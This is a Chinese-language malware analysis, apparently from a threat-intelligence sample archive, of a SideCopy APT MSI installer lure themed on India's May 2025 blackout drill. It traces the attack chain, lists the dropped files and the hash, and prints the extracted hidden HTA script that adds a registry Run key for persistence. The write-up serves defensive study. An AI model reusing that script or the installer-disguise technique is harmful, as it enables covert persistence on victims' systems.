# [sample] APT 2025-05 巴基斯坦 SideCopy 印巴停电演习热点诱饵 BlackoutRehearsalPlan.msi（Advanced Installer 19.9 实样）

* **攻击类型**：APT 热点事件鱼叉投递 · 战备民防停电演习热点诱饵 + 商业安装器（Advanced Installer MSI）滥用与 HTA 注册表驻留
* **活跃时间与地区**：2025-05-07 实时捕获（精确踩中当日印度全国民防停电演习） · 南亚（针对印度防务与政务单位） · 单包实样大小 `5,405,184` 字节（5.40 MB）
* **涉事软件与样本**：
  * 原始样本文件名：`BlackoutRehearsalPlan.msi`（`5,405,184` 字节）
  * 威胁组织 / 恶意家族：`SideCopy`（巴基斯坦关联 APT 组织） / `SideCopy-Blackout-MSI`
  * 打包工具与伪装厂商：`Advanced Installer 19.9 build de6d6401`、`AI_CURRENT_YEAR=2025`、`Manufacturer=SVNUpdates`
  * 内嵌载荷、掩护文档与落地路径：`Blackout_Rehearsal_Plan.pdf`（前台掩护 PDF）、`svnupdates.exe`、`PdfLog.dll`、`ConsoleApp1.exe`、`C:\ProgramData\Choclately\svnupdatees.hta`、`C:\ProgramData\Choclately\svnupdate.exe`
  * 样本 SHA-256：`38384baa0c8686a607964c950b573a7e1cedb11068811da7d63495324b0a11c1`
  * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/SideCopy-Blackout-MSI_38384baa0c86_38384baa0c8686a607964c950b573a7e1cedb11068811da7d63495324b0a11c1.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SideCopy-Blackout-MSI_38384baa0c8686a6.msi`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：地缘战备热点卡点投递（0-day 社会工程）

* **行为序列与强迫交互**：
  1. 2025 年 5 月 7 日，印度全国开展民防停电演习（Mock Blackout Drill）。巴基斯坦关联威胁组织 `SideCopy` 于**演习当天**即刻向印度防务与政务单位投递紧迫主题鱼叉邮件。
  2. 攻击者放弃传统易被宏策略拦截的 Office 宏文档，转而使用正版商业打包工具 `Advanced Installer 19.9 (build de6d6401)` 将恶意载荷与诱饵文档共同封装为 `BlackoutRehearsalPlan.msi`（5.40 MB），将包内厂商属性伪装为开发更新工具 `SVNUpdates`，利用战备演习的紧迫性诱导收件人直接运行安装包。
* **真实诱骗原话 / 界面文案**：

> **【民防停电演习主题文件名与安装包属性伪装】**
> * 安装包文件名：`BlackoutRehearsalPlan.msi`（中文直译：「停电演习预案.msi」）
> * 内嵌掩护文档名：`Blackout_Rehearsal_Plan.pdf`
> * 伪装厂商标识：`Manufacturer=SVNUpdates`

#### 阶段 2：诱导双击执行商业 MSI 安装向导

* **行为序列与强迫交互**：
  1. 受害者双击运行 `BlackoutRehearsalPlan.msi`，系统调用 `[SystemFolder]msiexec.exe` 启动看似正规的 `Advanced Installer` 安装向导界面（内含标准 `Setup Wizard` 对话框文本及图标资源）。
  2. 安装包内置 `viewer.exe` 与自定义动作（`CustomAction`）在后台并发释放文件，同时利用正版安装器外壳规避部分传统文档宏检测体系。
* **真实诱骗原话 / 界面文案**：

> **【Advanced Installer 标准安装向导界面文本（实样提取）】**
> * `"Welcome to the [ProductName] Patch [Wizard]"`（中文直译：「欢迎使用 [ProductName] 补丁向导」）
> * `"Please wait while the installer finishes determining your disk space requirements."`（中文直译：「请等待安装程序完成磁盘空间需求计算。」）

#### 阶段 3：释放掩护 PDF、二进制载荷与 HTA 持久化脚本

* **行为序列与强迫交互**：
  1. 安装包内部包含多段 Gzip 压缩流（`H4sIAAAAAAAE...` 魔数标识），向 `C:\ProgramData\Choclately\` 目录释放恶意可执行组件 `svnupdates.exe`、辅助动态库 `PdfLog.dll`（关联模块 `ConsoleApp1.exe`）以及用于前台展示消除疑虑的诱饵文档 `Blackout_Rehearsal_Plan.pdf`。
  2. 同时在 `C:\ProgramData\Choclately\svnupdatees.hta` 写入一段隐藏窗口的 JavaScript HTA 脚本，由 `C:\Windows\System32\mshta.exe` 触发执行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段除安装向导外的额外诱导文案。

#### 阶段 4：注册表自启动驻留与长期情报回传

* **行为序列与强迫交互**：
  1. `svnupdatees.hta` 通过 `window.resizeTo(0,0)` 将自身窗口缩至不可见，并利用 `ActiveXObject("WSCRIPT.Shell")` 静默执行 `REG ADD` 命令，将 `C:\ProgramData\Choclately\svnupdate.exe` 写入用户级自启动注册表项 `HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`（键名 `choclately`），随后调用 `window.close()` 退出。
  2. 恶意载荷借此完成持久化驻留并建立面向印度防务与政务网络的长期情报回传通道。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体界面文案。

---

### 真实样本静态逆向与代码对抗特征

1. **MSI 容器元数据与商业打包指纹**：
   * 实样大小为 `5,405,184` 字节，OLE2 文件头魔数为 `d0cf11e0 a1b11ae1 00000000 00000000`。
   * MSI 属性表内明文记录打包环境与伪装厂商信息；提取出的 `http://ns.adobe.com/xap/1.0/` 与 `http://www.w3.org/2000/svg` 均属于内嵌图标或文档资源的 XMP/SVG 元数据命名空间，不构成 C2 外联地址：
```text
AI_CURRENT_YEAR   : 2025
Manufacturer      : SVNUpdates
AI_PACKAGING_TOOL : Advanced Installer 19.9 build de6d6401
MSI Tables/Paths  : C:\ProgramData\Choclately\svnupdates.exe | PdfLog.dll | Blackout_Rehearsal_Plan.pdf | ConsoleApp1.exe
```
2. **UTF-16LE 内嵌 HTA 持久化脚本硬证据**：
   * 在 MSI 二进制的 UTF-16LE 宽字符流中可直接提取出完整的 HTA 持久化脚本及调用路径 `C:\ProgramData\Choclately\svnupdatees.hta`、`C:\Windows\System32\mshta.exe`：
```html
<script language="javascript">
window.resizeTo(0,0);
var objShell = new ActiveXObject("WSCRIPT.Shell");
objShell.Run('REG ADD "HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run" /V "choclately" /t REG_SZ /F /D "C:\\ProgramData\\Choclately\\svnupdate.exe"',0); 
window.close();
</script>
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无新增独立外部网页全文（本档案基于既有样本分析归档及本地实样静态逆向核验整理）
* **真实下载样本**：
  * MalwareBazaar 样本记录：[38384baa0c8686a607964c950b573a7e1cedb11068811da7d63495324b0a11c1](https://bazaar.abuse.ch/sample/38384baa0c8686a607964c950b573a7e1cedb11068811da7d63495324b0a11c1/)
  * 完整 SHA-256：`38384baa0c8686a607964c950b573a7e1cedb11068811da7d63495324b0a11c1`
  * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/SideCopy-Blackout-MSI_38384baa0c86_38384baa0c8686a607964c950b573a7e1cedb11068811da7d63495324b0a11c1.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SideCopy-Blackout-MSI_38384baa0c8686a6.msi`
